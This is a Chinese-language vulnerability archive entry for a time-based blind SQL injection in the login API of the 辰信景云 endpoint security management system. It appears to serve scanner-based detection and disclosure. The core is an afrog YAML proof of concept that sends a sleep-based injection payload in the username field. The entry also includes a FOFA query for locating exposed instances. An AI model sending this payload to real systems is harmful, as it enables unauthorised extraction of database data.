---
title: 'v-secure-cloud-login-sqli: 辰信领创 辰信景云终端安全管理系统 login SQL注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 辰信领创 辰信景云终端安全管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/v-secure-cloud-login-sqli.yaml
biupoc_url: https://poc.biu.life/ti/W7g0h7-8qEO9RFBfeu6DsRwdAnvMh1JI-agdtd19L7cCDaSrtljnaSqxxyvORHQ0x0bMJG4fAad2bShVyDhYm6ptcW8DS6DQ9BLdZu9QaRKXuhsxD05R0C-hXXYx33wlpEJw7LYRS5wjDhX6y8lS5yc
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E8%BE%B0%E4%BF%A1%E9%A2%86%E5%88%9B-%E8%BE%B0%E4%BF%A1%E6%99%AF%E4%BA%91%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-login-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17665616.html
- https://stack.chaitin.com/vuldb/detail/b0fe34a3-26a2-430c-8858-ee2daf78f4e0
- https://peiqi.wgpsec.org/wiki/webapp/%E8%BE%B0%E4%BF%A1%E9%A2%86%E5%88%9B/%E8%BE%B0%E4%BF%A1%E9%A2%86%E5%88%9B%20%E8%BE%B0%E4%BF%A1%E6%99%AF%E4%BA%91%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20login%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.ddpoc.com/DVB-2023-4873.html
- https://cn-sec.com/archives/1959147.html
- https://avd.aliyun.com/detail?id=AVD-2023-1678194
- https://zone.ci/aliyun/ali_highrisk/303471.html
- http://www.sxxdckj.com/cms/a/bei-jing-chen-xin-ling-chuang-xin-xi-ji-shu-you-xian-gong-si-chen-xin-jing-yun-zhong-duan-an-quan-guan-li-xi-tong-cun-zai-SQL-zhu-ru-lou-dong.html
---

# v-secure-cloud-login-sqli: 辰信领创 辰信景云终端安全管理系统 login SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/W7g0h7-8qEO9RFBfeu6DsRwdAnvMh1JI-agdtd19L7cCDaSrtljnaSqxxyvORHQ0x0bMJG4fAad2bShVyDhYm6ptcW8DS6DQ9BLdZu9QaRKXuhsxD05R0C-hXXYx33wlpEJw7LYRS5wjDhX6y8lS5yc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：辰信领创 辰信景云终端安全管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

辰信领创 辰信景云终端安全管理系统 login存在 SQL注入漏洞，攻击者通过漏洞可以获取数据库敏感信息FOFA: "辰信景云终端安全管理系统"

## PoC

```yaml
id: v-secure-cloud-login-sqli

info:
  name: 辰信领创 辰信景云终端安全管理系统 login SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |
    辰信领创 辰信景云终端安全管理系统 login存在 SQL注入漏洞，攻击者通过漏洞可以获取数据库敏感信息
    FOFA: "辰信景云终端安全管理系统"
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/%E8%BE%B0%E4%BF%A1%E9%A2%86%E5%88%9B/%E8%BE%B0%E4%BF%A1%E9%A2%86%E5%88%9B%20%E8%BE%B0%E4%BF%A1%E6%99%AF%E4%BA%91%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20login%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
  tags: v-secure,sqli
  created: 2023/08/09

rules:
  r0:
    request:
      method: POST
      path: /api/user/login
      body: |
        captcha=&password=21232f297a57a5a743894a0e4a801fc3&username=admin'and(select*from(select+sleep(10))a)='
    expression:  response.body.bcontains(b'"errorcode":') && response.body.bcontains(b'"error_str":') && response.latency <= 11000 &&  response.latency >= 10000 
  r1:
    request:
      method: POST
      path: /api/user/login
      body: |
        captcha=&password=21232f297a57a5a743894a0e4a801fc3&username=admin
    expression: response.body.bcontains(b'"errorcode":') && response.body.bcontains(b'"error_str":')  && response.latency <= 10000 
  r2:
    request:
      method: POST
      path: /api/user/login
      body: |
        captcha=&password=21232f297a57a5a743894a0e4a801fc3&username=admin'and(select*from(select+sleep(10))a)='
    expression: response.body.bcontains(b'"errorcode":') && response.body.bcontains(b'"error_str":')  && response.latency <= 11000 &&  response.latency >= 10000
expression:  r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_v-secure-cloud-login-sqli-辰信领创-辰信景云终端安全管理系统-login-sql注入.yaml`](../../pocs/2025/2025_v-secure-cloud-login-sqli-辰信领创-辰信景云终端安全管理系统-login-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/v-secure-cloud-login-sqli.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E8%BE%B0%E4%BF%A1%E9%A2%86%E5%88%9B-%E8%BE%B0%E4%BF%A1%E6%99%AF%E4%BA%91%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-login-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17665616.html
- https://stack.chaitin.com/vuldb/detail/b0fe34a3-26a2-430c-8858-ee2daf78f4e0
- https://peiqi.wgpsec.org/wiki/webapp/%E8%BE%B0%E4%BF%A1%E9%A2%86%E5%88%9B/%E8%BE%B0%E4%BF%A1%E9%A2%86%E5%88%9B%20%E8%BE%B0%E4%BF%A1%E6%99%AF%E4%BA%91%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20login%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.ddpoc.com/DVB-2023-4873.html
- https://cn-sec.com/archives/1959147.html
- https://avd.aliyun.com/detail?id=AVD-2023-1678194
- https://zone.ci/aliyun/ali_highrisk/303471.html
- http://www.sxxdckj.com/cms/a/bei-jing-chen-xin-ling-chuang-xin-xi-ji-shu-you-xian-gong-si-chen-xin-jing-yun-zhong-duan-an-quan-guan-li-xi-tong-cun-zai-SQL-zhu-ru-lou-dong.html
